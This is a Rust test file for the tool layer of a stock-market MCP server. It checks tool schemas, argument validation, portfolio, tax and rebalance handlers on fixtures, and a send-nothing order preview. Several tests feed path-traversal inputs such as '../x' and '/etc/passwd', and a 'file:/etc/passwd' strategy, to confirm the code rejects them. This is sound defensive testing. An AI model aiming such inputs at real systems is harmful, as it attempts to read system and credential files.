//! Tool layer tests: schemas, argument checks, size limits, and handlers
//! against fixtures (no network).

use super::handlers;
use super::*;
use crate::alerts::AlertStore;
use crate::api::{ChartData, Quote, SearchResult};
use crate::portfolio::{Lot, Portfolio};
use crate::views::fixtures::{Fixture, chart, quote};
use crate::watchlist::Watchlist;

/// The fixture market, with a year of daily bars for every known symbol
/// (enough for indicators, risk and backtests).
#[derive(Default)]
struct LongCharts(Fixture);

impl DataSource for LongCharts {
    async fn quotes(&self, symbols: &[&str]) -> Result<Vec<Quote>> {
        self.0.quotes(symbols).await
    }
    async fn chart(&self, symbol: &str, range: &str, interval: &str) -> Result<ChartData> {
        // Unknown symbols fail like Yahoo's 404.
        self.0.chart(symbol, range, interval).await?;
        let closes: Vec<f64> = (0..300)
            .map(|i| 100.0 + (i as f64 / 9.0).sin() * 8.0 + i as f64 * 0.05)
            .collect();
        Ok(chart(&closes, 1_700_000_000, 86_400, "INR"))
    }
    async fn search(&self, query: &str) -> Result<Vec<SearchResult>> {
        self.0.search(query).await
    }
    async fn pending_splits(&self, portfolio: &Portfolio) -> crate::corp_actions::PendingSplits {
        self.0.pending_splits(portfolio).await
    }
    fn portfolio(&self) -> Result<Portfolio> {
        self.0.portfolio()
    }
    fn portfolio_names(&self) -> Vec<String> {
        self.0.portfolio_names()
    }
    fn portfolio_named(&self, name: &str) -> Result<Portfolio> {
        self.0.portfolio_named(name)
    }
    fn watchlist(&self) -> Result<Watchlist> {
        self.0.watchlist()
    }
    fn alerts(&self) -> Result<AlertStore> {
        self.0.alerts()
    }
}

fn ctx() -> ToolContext<LongCharts> {
    ToolContext::new(LongCharts::default(), Market::In)
}

async fn call(name: &str, args: Value) -> Result<Value> {
    ctx().call(name, &args).await
}

async fn data(name: &str, args: Value) -> Value {
    let v = call(name, args)
        .await
        .unwrap_or_else(|e| panic!("{name}: {e:#}"));
    assert_eq!(v["note"], NOTE, "{name} has no note");
    v["data"].clone()
}

fn keys(v: &Value) -> Vec<&str> {
    v.as_object()
        .map(|o| o.keys().map(String::as_str).collect())
        .unwrap_or_default()
}

// ── schemas ──

#[test]
fn tool_names_are_unique_and_valid() {
    let mut names: Vec<&str> = TOOLS.iter().map(|t| t.name).collect();
    names.push(ORDER_PREVIEW.name);
    for n in &names {
        assert!(
            !n.is_empty() && n.len() <= 64 && n.chars().all(|c| c.is_ascii_lowercase() || c == '_'),
            "bad tool name {n}"
        );
    }
    let mut sorted = names.clone();
    sorted.sort();
    sorted.dedup();
    assert_eq!(sorted.len(), names.len(), "duplicate tool names");
    // The tools the roadmap promises.
    for wanted in [
        "quote",
        "history",
        "technical",
        "risk",
        "search",
        "markets",
        "mf_search",
        "mf_nav",
        "mf_sip",
        "options_chain",
        "options_pcr",
        "options_maxpain",
        "options_payoff",
        "screen",
        "backtest",
        "portfolio_summary",
        "holdings_lots",
        "tax_estimate",
        "calendar",
        "goal_sip",
        "goal_retire",
        "goal_education",
        "alerts_list",
        "watchlist",
        "verdict",
        "scorecard",
        "insights",
        "events",
        "quarterly_results",
        "options_oi",
        "tax_advance",
        "harvest",
        "rebalance",
    ] {
        assert!(names.contains(&wanted), "missing tool {wanted}");
    }
}

#[test]
fn schemas_are_closed_objects_with_described_params() {
    for t in TOOLS.iter().chain([&ORDER_PREVIEW]) {
        assert!(t.description.len() > 40, "{} needs a description", t.name);
        assert!(!t.title.is_empty());
        let s = t.input_schema();
        assert_eq!(s["type"], "object", "{}", t.name);
        assert_eq!(s["additionalProperties"], false, "{}", t.name);
        let props = s["properties"].as_object().unwrap();
        assert_eq!(props.len(), t.params.len(), "{}: duplicate params", t.name);
        for (name, p) in props {
            let desc = p["description"].as_str().unwrap_or("");
            assert!(desc.len() > 5, "{}.{} needs a description", t.name, name);
            let ty = p["type"].as_str().unwrap();
            assert!(
                ["string", "number", "integer", "boolean", "array"].contains(&ty),
                "{}.{}: {ty}",
                t.name,
                name
            );
            if let Some(values) = p.get("enum") {
                assert!(!values.as_array().unwrap().is_empty());
            }
            if let (Some(lo), Some(hi)) = (p["minimum"].as_f64(), p["maximum"].as_f64()) {
                assert!(lo < hi, "{}.{} range", t.name, name);
            }
        }
        for r in s["required"].as_array().unwrap() {
            assert!(props.contains_key(r.as_str().unwrap()), "{}: {r}", t.name);
        }
    }
}

#[test]
fn market_parameter_lists_every_market() {
    let codes = market_codes();
    for m in ["in", "us", "crypto", "fx", "commodity", "uk", "jp"] {
        assert!(codes.iter().any(|c| c == m), "{m} missing from {codes:?}");
    }
    let quote = TOOLS.iter().find(|t| t.name == "quote").unwrap();
    assert_eq!(
        quote.input_schema()["properties"]["market"]["enum"]
            .as_array()
            .unwrap()
            .len(),
        codes.len()
    );
}

#[test]
fn backtest_description_names_every_builtin_strategy() {
    let t = TOOLS.iter().find(|t| t.name == "backtest").unwrap();
    let desc = t.params.iter().find(|p| p.name == "strategy").unwrap();
    for name in crate::backtest::rules::builtin_names() {
        assert!(
            desc.description.contains(name),
            "strategy {name} not listed"
        );
    }
}

#[test]
fn order_preview_is_offered_only_when_allowed() {
    let mut c = ctx();
    assert!(c.find("order_preview").is_none());
    assert_eq!(c.tools().len(), TOOLS.len());
    c.allow_orders = true;
    assert!(c.find("order_preview").is_some());
    // Nothing that sounds like placing or cancelling an order.
    for t in c.tools() {
        for word in ["place", "cancel", "execute", "submit"] {
            assert!(!t.name.contains(word), "{}", t.name);
        }
    }
}

// ── arguments ──

fn tool(name: &str) -> &'static Tool {
    TOOLS.iter().find(|t| t.name == name).unwrap()
}

#[test]
fn args_reject_unknown_and_missing_arguments() {
    let e = Args::parse(tool("quote"), &json!({"symbol": ["TCS"]})).unwrap_err();
    assert!(e.to_string().contains("Unknown argument 'symbol'"), "{e}");
    assert!(e.to_string().contains("symbols"), "{e}");
    let e = Args::parse(tool("quote"), &json!({})).unwrap_err();
    assert!(
        e.to_string()
            .contains("Missing required argument 'symbols'")
    );
    let e = Args::parse(tool("watchlist"), &json!({"x": 1})).unwrap_err();
    assert!(e.to_string().contains("accepted: none"), "{e}");
    assert!(Args::parse(tool("watchlist"), &Value::Null).is_ok());
    assert!(Args::parse(tool("quote"), &json!([1])).is_err());
}

#[test]
fn args_accept_what_small_models_send() {
    // Arguments as a JSON string, numbers as strings, a list as "A, B".
    let a = Args::parse(
        tool("goal_sip"),
        &json!(r#"{"target": "1,00,00,000", "years": "15"}"#),
    )
    .unwrap();
    assert_eq!(a.f64("target"), Some(10_000_000.0));
    assert_eq!(a.i64("years"), Some(15));
    let a = Args::parse(tool("quote"), &json!({"symbols": "TCS, INFY"})).unwrap();
    assert_eq!(a.list("symbols"), ["TCS", "INFY"]);
    let a = Args::parse(
        tool("screen"),
        &json!({"category": "Growth", "market": "US"}),
    )
    .unwrap();
    assert_eq!(a.str("category"), Some("growth"));
    assert_eq!(a.market(Market::In), Market::Us);
    let a = Args::parse(tool("mf_nav"), &json!({"scheme": 122639})).unwrap();
    assert_eq!(a.str("scheme"), Some("122639"));
}

#[test]
fn args_check_ranges_types_and_enums() {
    let bad = [
        ("goal_sip", json!({"target": 1e6, "years": 0})),
        ("goal_sip", json!({"target": 1e6, "years": 2.5})),
        ("goal_sip", json!({"target": "lots", "years": 5})),
        ("history", json!({"symbol": "TCS", "limit": 5000})),
        ("history", json!({"symbol": "TCS", "period": "7x"})),
        ("history", json!({"symbol": ""})),
        ("quote", json!({"symbols": []})),
        (
            "quote",
            json!({"symbols": (0..26).map(|i| format!("S{i}")).collect::<Vec<_>>()}),
        ),
        ("quote", json!({"symbols": ["TCS"], "market": "mars"})),
        ("markets", json!({"crypto": "maybe"})),
    ];
    for (name, args) in bad {
        assert!(
            Args::parse(tool(name), &args).is_err(),
            "{name} accepted {args}"
        );
    }
}

// ── envelope and size ──

#[test]
fn envelope_adds_the_note_and_cuts_long_lists() {
    let small = envelope(json!({"a": [1, 2, 3]}), 10_000);
    assert_eq!(small["data"]["a"].as_array().unwrap().len(), 3);
    assert_eq!(small["note"], NOTE);
    assert!(small.get("truncated").is_none());

    let rows: Vec<Value> = (0..2000).map(|i| json!({"i": i, "x": "row"})).collect();
    let big = envelope(json!({"rows": rows, "keep": [1, 2]}), 4_000);
    assert!(serde_json::to_string(&big).unwrap().len() <= 4_000);
    assert!(big["truncated"].is_string());
    let kept = big["data"]["rows"].as_array().unwrap();
    assert!(!kept.is_empty() && kept.len() < 2000);
    // The first rows are kept, in order.
    assert_eq!(kept[0]["i"], 0);
    assert_eq!(big["data"]["keep"], json!([1, 2]));
}

// ── handlers ──

#[tokio::test]
async fn every_tool_has_a_handler() {
    let mut c = ctx();
    c.allow_orders = true;
    for t in c.tools() {
        // Missing arguments fail before the handler; a known tool with no
        // handler would say so instead.
        let err = c
            .call(t.name, &json!({}))
            .await
            .err()
            .map(|e| e.to_string());
        if let Some(e) = err {
            assert!(!e.contains("has no handler"), "{}: {e}", t.name);
        }
    }
    let e = c.call("place_order", &json!({})).await.unwrap_err();
    assert!(e.to_string().contains("Unknown tool 'place_order'"), "{e}");
}

#[tokio::test]
async fn quote_resolves_bare_tickers_and_lists_missing() {
    let d = data("quote", json!({"symbols": ["TCS", "NOPE"]})).await;
    assert_eq!(d["quotes"][0]["symbol"], "TCS.NS");
    assert_eq!(d["quotes"][0]["price"], 4100.0);
    assert_eq!(d["missing"], json!(["NOPE.NS"]));
    let e = call("quote", json!({"symbols": ["NOPE"]}))
        .await
        .unwrap_err();
    assert!(e.to_string().contains("No quote for NOPE.NS"), "{e}");
}

#[tokio::test]
async fn history_keeps_the_latest_bars_and_summarizes() {
    let d = data(
        "history",
        json!({"symbol": "TCS", "period": "1y", "limit": 5}),
    )
    .await;
    assert_eq!(d["bar_count"], 300);
    assert_eq!(d["bars"].as_array().unwrap().len(), 5);
    assert_eq!(d["bars_shown"], 5);
    assert!(d["change_percent"].is_number());
    assert!(d["period_high"].as_f64().unwrap() >= d["period_low"].as_f64().unwrap());
}

#[tokio::test]
async fn technical_and_risk_match_their_json_commands() {
    let t = data("technical", json!({"symbol": "INFY"})).await;
    assert_eq!(t["symbol"], "INFY.NS");
    for k in ["rsi_14", "macd", "bollinger", "sma_200", "bias"] {
        assert!(t.get(k).is_some(), "technical lacks {k}");
    }
    // Indicators are computed on daily bars whatever the period.
    let y = data("technical", json!({"symbol": "INFY", "period": "1y"})).await;
    assert_eq!(y["interval"], "1d");
    let r = data("risk", json!({"symbol": "INFY", "period": "2y"})).await;
    for k in [
        "volatility_percent",
        "sharpe",
        "max_drawdown",
        "var_95_percent",
    ] {
        assert!(r.get(k).is_some(), "risk lacks {k}");
    }
    let e = call("risk", json!({"symbol": "NOPE"})).await.unwrap_err();
    assert!(
        format!("{e:#}").contains("No price history for NOPE.NS"),
        "{e:#}"
    );
}

#[tokio::test]
async fn markets_watchlist_alerts_and_search() {
    let m = data("markets", json!({})).await;
    assert_eq!(m["indices"][0]["symbol"], "^NSEI");
    let w = data("watchlist", json!({})).await;
    assert_eq!(w["watchlist"].as_array().unwrap().len(), 2);
    let a = data("alerts_list", json!({})).await;
    let status: Vec<&str> = a["alerts"]
        .as_array()
        .unwrap()
        .iter()
        .map(|r| r["status"].as_str().unwrap())
        .collect();
    assert_eq!(status, ["triggered", "waiting", "no_price"]);
    let s = data("search", json!({"query": "tcs", "limit": 1})).await;
    assert_eq!(s["results"].as_array().unwrap().len(), 1);
}

#[tokio::test]
async fn portfolio_tools_never_value_missing_prices() {
    let p = data("portfolio_summary", json!({})).await;
    assert_eq!(
        keys(&p)[..4],
        ["holdings", "totals", "unpriced", "unconverted"]
    );
    assert_eq!(p["unpriced"], json!(["DELISTED.NS"]));
    assert_eq!(p["totals"]["value"], 41000.0 + 7500.0);

    let lots = data("holdings_lots", json!({"symbol": "TCS"})).await;
    assert_eq!(lots["total_lots"], 1);
    assert_eq!(lots["lots"][0]["symbol"], "TCS.NS");
    assert_eq!(lots["lots"][0]["term"], "short");
    assert_eq!(lots["long_term_after_months"], 12);
    let e = call("holdings_lots", json!({"symbol": "WIPRO"}))
        .await
        .unwrap_err();
    assert!(e.to_string().contains("not in the portfolio"), "{e}");

    let tax = data("tax_estimate", json!({})).await;
    assert_eq!(tax["country"], "India");
    assert!(tax["if_sold_today"]["short_term_gains"].as_f64().unwrap() > 0.0);
    assert_eq!(tax["unpriced"], json!(["DELISTED.NS"]));
    assert!(tax["ltcg_exemption_left"].is_number());

    let adv = data("tax_advance", json!({"paid": 5000})).await;
    assert!(adv["quarters"].as_array().unwrap().len() == 4);
    assert_eq!(adv["total_paid"], 5000.0);

    let harv = data("harvest", json!({})).await;
    assert_eq!(harv["country"], "in");
    assert_eq!(harv["unpriced"], json!(["DELISTED.NS"]));

    // Rebalance on a portfolio without unpriced holdings succeeds and computes weights.
    let mut f = Fixture::default();
    f.portfolio.remove("DELISTED.NS");
    let c = ToolContext::new(LongCharts(f), Market::In);
    let reb = c
        .call("rebalance", &json!({"inflow": 10000}))
        .await
        .unwrap();
    assert_eq!(reb["data"]["inflow"], 10000.0);
    assert_eq!(reb["data"]["items"].as_array().unwrap().len(), 2);
}

/// 100 TCS bought at 3,000 in 2023, then a 2:1 split Yahoo reports (the
/// price, 1,550, is in the new share count) that `portfolio actions
/// --apply` has not recorded yet.
fn pending_split_fixture() -> Fixture {
    let mut f = Fixture::default();
    f.portfolio = Portfolio::default();
    f.portfolio
        .add_lot("TCS.NS", Lot::new(100.0, 3000.0, "2023-01-02", "manual"));
    f.quotes = vec![quote("TCS.NS", Some(1550.0), 0.0, "INR")];
    f.splits = vec![(
        "TCS.NS".into(),
        vec![crate::portfolio::Split::new("2026-10-01", 2.0, 1.0)],
    )];
    f
}

#[tokio::test]
async fn the_tax_estimate_says_a_pending_indian_event_may_be_a_bonus() {
    // Yahoo reports a 1:1 bonus as a 2:1 split; until `portfolio actions
    // --apply` asks NSE, the estimate counts it as a split and says the
    // figures differ if it is a bonus (zero-cost shares of their own date).
    let c = ToolContext::new(LongCharts(pending_split_fixture()), Market::In);
    let tax = c.call("tax_estimate", &json!({})).await.unwrap()["data"].clone();
    assert!(
        tax["warnings"]
            .as_array()
            .unwrap()
            .iter()
            .any(|w| w.as_str().unwrap().contains("may be a bonus issue")),
        "{}",
        tax["warnings"]
    );
}

#[tokio::test]
async fn tax_and_harvest_count_a_split_the_lots_have_not_taken_yet() {
    let c = ToolContext::new(LongCharts(pending_split_fixture()), Market::In);
    // 200 × 1,550 − 3,00,000 = +10,000 long term, not a −1,45,000 loss on 100.
    let tax = c.call("tax_estimate", &json!({})).await.unwrap()["data"].clone();
    assert_eq!(tax["holdings"][0]["value"], 310_000.0);
    assert_eq!(tax["if_sold_today"]["long_term_gains"], 10_000.0);
    assert_eq!(tax["if_sold_today"]["long_term_losses"], 0.0);
    assert!(
        tax["warnings"][0]
            .as_str()
            .is_some_and(|w| w.contains("TCS.NS split pending")),
        "{}",
        tax["warnings"]
    );

    let harv = c.call("harvest", &json!({})).await.unwrap()["data"].clone();
    assert_eq!(harv["loss_candidates"], json!([]));
    assert_eq!(harv["total_lt_loss_harvestable"], 0.0);
    assert!(
        harv["notes"]
            .as_array()
            .unwrap()
            .iter()
            .any(|n| n.as_str().unwrap().contains("TCS.NS split pending")),
        "{}",
        harv["notes"]
    );
}

#[tokio::test]
async fn a_rebalance_says_a_pending_indian_event_may_be_a_bonus() {
    // The plan sizes sells from lots with the event counted as a split, as
    // `tax` does, so it carries the same caveat.
    let mut f = pending_split_fixture();
    f.portfolio
        .add_lot("INFY.NS", Lot::new(100.0, 1500.0, "2023-01-02", "manual"));
    f.quotes.push(quote("INFY.NS", Some(1550.0), 0.0, "INR"));
    let c = ToolContext::new(LongCharts(f), Market::In);
    let reb = c
        .call("rebalance", &json!({"inflow": 10000}))
        .await
        .unwrap()["data"]
        .clone();
    assert!(
        reb["warnings"]
            .as_array()
            .unwrap()
            .iter()
            .any(|w| w.as_str().unwrap().contains("may be a bonus issue")),
        "{}",
        reb["warnings"]
    );
}

#[tokio::test]
async fn rebalance_counts_a_split_the_lots_have_not_taken_yet() {
    let mut f = pending_split_fixture();
    f.portfolio
        .add_lot("INFY.NS", Lot::new(100.0, 1500.0, "2023-01-02", "manual"));
    f.quotes.push(quote("INFY.NS", Some(1550.0), 0.0, "INR"));
    let c = ToolContext::new(LongCharts(f), Market::In);
    let reb = c
        .call("rebalance", &json!({"inflow": 10000}))
        .await
        .unwrap()["data"]
        .clone();
    // TCS 200 × 1,550 and INFY 100 × 1,550: TCS is two thirds, not half.
    assert_eq!(reb["total_value"], 465_000.0);
    let tcs = reb["items"]
        .as_array()
        .unwrap()
        .iter()
        .find(|i| i["symbol"] == "TCS.NS")
        .unwrap();
    assert_eq!(tcs["current_value"], 310_000.0);
    assert!(
        reb["warnings"]
            .as_array()
            .unwrap()
            .iter()
            .any(|w| w.as_str().unwrap().contains("TCS.NS split pending")),
        "{}",
        reb["warnings"]
    );
}

/// The fixture with a second portfolio, `retirement`, holding only
/// Reliance (2 shares at 1,000; the fixture prices it at 1,300).
fn two_portfolios() -> ToolContext<LongCharts> {
    let mut f = Fixture::default();
    let mut retirement = Portfolio::default();
    retirement.add("RELIANCE.NS", 2.0, 1000.0);
    f.named = vec![("retirement".into(), retirement)];
    ToolContext::new(LongCharts(f), Market::In)
}

#[tokio::test]
async fn portfolio_tools_read_the_portfolio_they_name() {
    let c = two_portfolios();
    // Without a name: the active portfolio, and the names the model may pass.
    let v = c.call("portfolio_summary", &json!({})).await.unwrap();
    assert_eq!(v["data"]["portfolio"], "default");
    assert_eq!(v["data"]["portfolios"], json!(["default", "retirement"]));
    assert_eq!(v["data"]["totals"]["value"], 41000.0 + 7500.0);

    for name in ["retirement", "Retirement"] {
        let v = c
            .call("portfolio_summary", &json!({"portfolio": name}))
            .await
            .unwrap();
        let d = &v["data"];
        assert_eq!(d["portfolio"], "retirement", "{name}");
        assert_eq!(d["portfolios"], json!(["default", "retirement"]));
        assert_eq!(d["totals"]["value"], 2600.0, "{name}");
        assert_eq!(d["holdings"].as_array().unwrap().len(), 1);
        assert_eq!(d["holdings"][0]["symbol"], "RELIANCE.NS");
    }
    // `default` names the main portfolio.
    let v = c
        .call("portfolio_summary", &json!({"portfolio": "default"}))
        .await
        .unwrap();
    assert_eq!(v["data"]["portfolio"], "default");
    assert_eq!(v["data"]["totals"]["value"], 41000.0 + 7500.0);

    // The other portfolio tools read it too.
    let lots = c
        .call("holdings_lots", &json!({"portfolio": "retirement"}))
        .await
        .unwrap();
    assert_eq!(lots["data"]["total_lots"], 1);
    assert_eq!(lots["data"]["lots"][0]["symbol"], "RELIANCE.NS");
    let e = c
        .call(
            "holdings_lots",
            &json!({"portfolio": "retirement", "symbol": "TCS"}),
        )
        .await
        .unwrap_err();
    assert!(e.to_string().contains("not in the portfolio"), "{e}");
    let tax = c
        .call("tax_estimate", &json!({"portfolio": "retirement"}))
        .await
        .unwrap();
    // The default portfolio's unpriced holding is not in this one.
    assert_eq!(tax["data"]["unpriced"], json!([]));
    let reb = c
        .call(
            "rebalance",
            &json!({"portfolio": "retirement", "inflow": 10000}),
        )
        .await
        .unwrap();
    assert_eq!(reb["data"]["items"].as_array().unwrap().len(), 1);
    let harv = c
        .call("harvest", &json!({"portfolio": "retirement"}))
        .await
        .unwrap();
    assert_eq!(harv["data"]["country"], "in");
}

#[tokio::test]
async fn an_unknown_portfolio_is_an_error_that_lists_the_names() {
    let c = two_portfolios();
    let e = c
        .call("portfolio_summary", &json!({"portfolio": "kids"}))
        .await
        .unwrap_err();
    // What the model sees: not hidden as a local-data error.
    let msg = client_error(&e);
    assert!(msg.contains("No portfolio named 'kids'"), "{msg}");
    assert!(msg.contains("default, retirement"), "{msg}");

    // Every tool that takes a portfolio refuses it the same way.
    let takes: Vec<&Tool> = TOOLS
        .iter()
        .filter(|t| t.params.iter().any(|p| p.name == "portfolio"))
        .collect();
    for name in [
        "portfolio_summary",
        "holdings_lots",
        "tax_estimate",
        "harvest",
        "rebalance",
    ] {
        assert!(takes.iter().any(|t| t.name == name), "{name}");
    }
    for t in takes {
        let mut args = json!({"portfolio": "kids"});
        for p in t.params.iter().filter(|p| p.required) {
            args[p.name] = match p.kind {
                Kind::Str => json!("TCS"),
                _ => json!(1),
            };
        }
        let e = c.call(t.name, &args).await.unwrap_err();
        assert!(
            e.to_string().contains("No portfolio named 'kids'"),
            "{}: {e}",
            t.name
        );
    }
}

#[tokio::test]
async fn portfolio_names_never_reach_a_path() {
    let c = two_portfolios();
    for bad in [
        "../x",
        "..",
        "a/b",
        "..\\x",
        "retirement.json",
        "/etc/passwd",
    ] {
        let e = c
            .call("portfolio_summary", &json!({"portfolio": bad}))
            .await
            .unwrap_err();
        assert!(
            e.to_string().contains("Invalid portfolio name"),
            "{bad}: {e}"
        );
    }
    // Refused before any portfolio is listed or read, by the default
    // `DataSource` too.
    let e = crate::views::resolve_portfolio_name("../x", || panic!("listed for ../x")).unwrap_err();
    assert!(e.to_string().contains("Invalid portfolio name"), "{e}");
    let e = crate::commands::OfflineSource
        .portfolio_named("../x")
        .unwrap_err();
    assert!(e.to_string().contains("Invalid portfolio name"), "{e}");
}

#[tokio::test]
async fn lots_are_long_term_after_twelve_months() {
    let mut f = Fixture::default();
    f.portfolio = Portfolio::default();
    f.portfolio
        .add_lot("TCS.NS", Lot::new(4.0, 3000.0, "2023-01-02", "manual"));
    let c = ToolContext::new(LongCharts(f), Market::In);
    let v = c.call("holdings_lots", &json!({})).await.unwrap();
    assert_eq!(v["data"]["lots"][0]["term"], "long");
    assert!(v["data"]["lots"][0]["days_held"].as_i64().unwrap() > 365);
}

#[tokio::test]
async fn goal_horizons_are_exclusive() {
    let e = call("goal_sip", json!({"target": 1e6, "years": 2, "months": 18}))
        .await
        .unwrap_err();
    assert!(e.to_string().contains("only one"), "{e}");
    let e = call(
        "goal_sip",
        json!({"target": 1e6, "months": 18, "by": "2030-01"}),
    )
    .await
    .unwrap_err();
    assert!(e.to_string().contains("only one"), "{e}");
    let ok = data("goal_sip", json!({"target": 1e6, "months": 18})).await;
    assert_eq!(ok["months"], 18);
}

#[tokio::test]
async fn goals_are_pure_and_rounded() {
    let sip = data("goal_sip", json!({"target": 10_000_000, "years": 15})).await;
    assert_eq!(sip["goal"], "sip");
    assert_eq!(sip["currency"], "INR");
    let monthly = sip["monthly_sip"].as_f64().unwrap();
    // ₹1 Cr in 15 years at 12% (effective monthly rate): ₹21,011.
    assert!((20_000.0..22_000.0).contains(&monthly), "{monthly}");
    assert_eq!(sip["schedule"].as_array().unwrap().len(), 15);

    let r = data(
        "goal_retire",
        json!({"monthly_expense": 80000, "years_to_retire": 20, "years_in_retirement": 25, "market": "us"}),
    )
    .await;
    assert_eq!(r["goal"], "retire");
    assert_eq!(r["currency"], "USD");
    assert!(r["corpus"].as_f64().unwrap() > r["monthly_expense_today"].as_f64().unwrap());

    let e = data("goal_education", json!({"cost": 2_500_000, "years": 10})).await;
    assert!(e["future_cost"].as_f64().unwrap() > 2_500_000.0);
}

#[tokio::test]
async fn screen_runs_on_the_quotes_of_the_universe() {
    let d = data("screen", json!({"category": "momentum", "limit": 2})).await;
    assert_eq!(d["universe"], "India");
    let stocks = d["stocks"].as_array().unwrap();
    assert_eq!(stocks.len(), 2);
    // Biggest gainers first: TCS +1.5%, RELIANCE +0.8%.
    assert_eq!(stocks[0]["symbol"], "TCS.NS");
    assert_eq!(stocks[1]["symbol"], "RELIANCE.NS");
    let e = call("screen", json!({"category": "growth", "market": "crypto"}))
        .await
        .unwrap_err();
    assert!(e.to_string().contains("stock markets only"), "{e}");
}

#[tokio::test]
async fn backtest_uses_builtins_only_and_drops_the_equity_curve() {
    let d = data(
        "backtest",
        json!({"symbol": "TCS", "strategy": "sma", "period": "1y"}),
    )
    .await;
    assert_eq!(d["symbol"], "TCS.NS");
    assert!(d.get("equity").is_none());
    assert!(d["total_return_percent"].is_number());
    assert!(d["trades"].as_array().unwrap().len() <= 10);
    let e = call(
        "backtest",
        json!({"symbol": "TCS", "strategy": "file:/etc/passwd"}),
    )
    .await
    .unwrap_err();
    assert!(e.to_string().contains("Built-in strategies"), "{e}");
}

#[tokio::test]
async fn order_preview_sends_nothing_and_returns_the_command() {
    let mut c = ctx();
    c.allow_orders = true;
    let v = c
        .call(
            "order_preview",
            &json!({"side": "buy", "symbol": "TCS", "quantity": 2, "limit": 4000, "broker": "zerodha"}),
        )
        .await
        .unwrap();
    let d = &v["data"];
    assert!(d["status"].as_str().unwrap().contains("nothing was sent"));
    assert_eq!(d["estimated_value_inr"], 8000.0);
    assert_eq!(
        d["command"],
        "stockwise trade buy TCS 2 --broker zerodha --limit 4000"
    );
    assert!(
        d["dry_run_command"]
            .as_str()
            .unwrap()
            .ends_with("--dry-run")
    );
    // A buy stop below the market is refused, as `trade` would.
    let e = c
        .call(
            "order_preview",
            &json!({"side": "buy", "symbol": "TCS", "quantity": 1, "trigger": 10, "broker": "angel"}),
        )
        .await;
    assert!(e.is_err());
}

#[tokio::test]
async fn order_preview_quotes_symbols_a_shell_would_split() {
    let mut f = Fixture::default();
    f.quotes.push(quote("M&M.NS", Some(3000.0), 0.0, "INR"));
    f.quotes
        .push(quote("BAJAJ-AUTO.NS", Some(9000.0), 0.0, "INR"));
    let mut c = ToolContext::new(f, Market::In);
    c.allow_orders = true;
    let args = |symbol: &str| json!({"side": "buy", "symbol": symbol, "quantity": 2, "limit": 3000, "broker": "zerodha"});
    let mm = c.call("order_preview", &args("M&M")).await.unwrap();
    assert_eq!(
        mm["data"]["command"],
        "stockwise trade buy 'M&M' 2 --broker zerodha --limit 3000"
    );
    assert_eq!(
        mm["data"]["dry_run_command"],
        "stockwise trade buy 'M&M' 2 --broker zerodha --limit 3000 --dry-run"
    );
    // Single quotes work in bash, zsh and PowerShell; cmd.exe needs double.
    let next = mm["data"]["next_step"].as_str().unwrap();
    assert!(
        next.contains("cmd.exe") && next.contains("double quotes"),
        "{next}"
    );
    // Plain symbols, hyphens included, stay unquoted.
    let bajaj = c.call("order_preview", &args("BAJAJ-AUTO")).await.unwrap();
    assert_eq!(
        bajaj["data"]["command"],
        "stockwise trade buy BAJAJ-AUTO 2 --broker zerodha --limit 3000"
    );
    assert!(
        !bajaj["data"]["next_step"]
            .as_str()
            .unwrap()
            .contains("cmd.exe"),
        "no quote, no cmd.exe note"
    );
}

#[tokio::test]
async fn order_preview_refuses_aliases_the_trade_command_would_not_apply() {
    let mut f = Fixture::default();
    f.quotes
        .push(quote("HDFCBANK.NS", Some(1700.0), 0.0, "INR"));
    f.quotes.push(quote("LT.NS", Some(3600.0), 0.0, "INR"));
    let mut c = ToolContext::new(f, Market::In);
    c.allow_orders = true;
    let args = |symbol: &str| json!({"side": "buy", "symbol": symbol, "quantity": 1, "limit": 1700, "broker": "zerodha"});
    for (typed, ticker) in [("HDFC", "HDFCBANK"), ("L&T", "LT"), ("hdfc.ns", "HDFCBANK")] {
        let e = c.call("order_preview", &args(typed)).await.unwrap_err();
        let msg = e.to_string();
        assert!(
            msg.contains("alias") && msg.contains(ticker),
            "{typed}: {msg}"
        );
    }
    // The real ticker previews, and prices the instrument the command trades.
    let ok = c.call("order_preview", &args("HDFCBANK")).await.unwrap();
    assert_eq!(ok["data"]["symbol"], "HDFCBANK");
    assert_eq!(ok["data"]["last_price"], 1700.0);
    assert_eq!(
        ok["data"]["command"],
        "stockwise trade buy HDFCBANK 1 --broker zerodha --limit 1700"
    );
    // An index name is not an NSE equity.
    let e = c.call("order_preview", &args("NIFTY")).await.unwrap_err();
    assert!(e.to_string().contains("not an NSE equity"), "{e}");
}

#[tokio::test]
async fn failures_are_errors_the_model_can_read() {
    let f = Fixture::default();
    *f.fail.lock().unwrap() = Some("Yahoo Finance is unreachable".into());
    let c = ToolContext::new(f, Market::In);
    let e = c
        .call("quote", &json!({"symbols": ["TCS"]}))
        .await
        .unwrap_err();
    assert!(e.to_string().contains("unreachable"), "{e}");
    let _ = quote("X", None, 0.0, "INR");
}

// ── packaging metadata kept in step with the tools ──

/// A file from the repository, or None in the crates.io package.
fn repo_file(path: &str) -> Option<String> {
    std::fs::read_to_string(format!("{}/{}", env!("CARGO_MANIFEST_DIR"), path)).ok()
}

fn semver(v: &str) -> (u64, u64, u64) {
    let mut parts = v.split('.').map(|p| p.parse::<u64>().unwrap_or(0));
    (
        parts.next().unwrap_or(0),
        parts.next().unwrap_or(0),
        parts.next().unwrap_or(0),
    )
}

#[test]
fn mcp_registry_entry_runs_the_mcp_subcommand() {
    let Some(text) = repo_file("server.json") else {
        return;
    };
    let s: Value = serde_json::from_str(&text).unwrap();
    let name = s["name"].as_str().unwrap();
    assert_eq!(name, "io.github.iamsaquib8/stockwise");
    assert!(s["description"].as_str().unwrap().len() <= 100);
    let version = s["version"].as_str().unwrap();
    // Never behind the crate: the entry describes a release that has `mcp`.
    assert!(semver(version) >= semver(env!("CARGO_PKG_VERSION")));
    for p in s["packages"].as_array().unwrap() {
        assert_eq!(p["transport"]["type"], "stdio");
        assert_eq!(
            p["packageArguments"],
            json!([{"type": "positional", "value": "mcp"}])
        );
        let id = p["identifier"].as_str().unwrap();
        match p["version"].as_str() {
            Some(v) => assert_eq!(v, version, "{id}"),
            None => assert!(id.ends_with(&format!(":{version}")), "{id}"),
        }
    }
    // crates.io and PyPI verify ownership with this line in the README.
    let readme = repo_file("README.md").unwrap();
    // The registry reads it from the crates.io README as visible text, and
    // crates.io strips HTML comments: a commented-out marker does not count.
    let marker = format!("mcp-name: {name}");
    let visible = readme
        .split("<!--")
        .enumerate()
        .map(|(i, part)| {
            if i == 0 {
                part
            } else {
                part.split_once("-->").map_or("", |(_, after)| after)
            }
        })
        .any(|text| text.contains(&marker));
    assert!(
        visible,
        "README must show `{marker}` outside an HTML comment"
